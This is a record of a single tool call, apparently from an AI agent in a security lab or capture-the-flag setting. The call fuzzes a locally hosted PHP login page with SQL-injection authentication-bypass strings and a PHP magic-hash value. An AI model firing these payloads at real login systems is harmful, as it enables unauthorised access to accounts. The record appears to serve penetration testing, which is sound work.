# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量测试多种认证绕过 payload，观察响应差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-requests":10,"query":{"password":"{{params(pw)}}","username":"{{params(user)}}"},"url":"http://127.0.0.1:32853/index.php","variables":{"pw":["x","240610708","240610708","240610708","anything' or '1'='1","' OR 1=1 -- ","1\" or \"1\"=\"1"],"user":["admin' or '1'='1","admin' -- ","admin' -- ","' or 1=1 -- ","admin","admin","admin"]}},"identifier":"test_varied_bypass_payloads"}
```

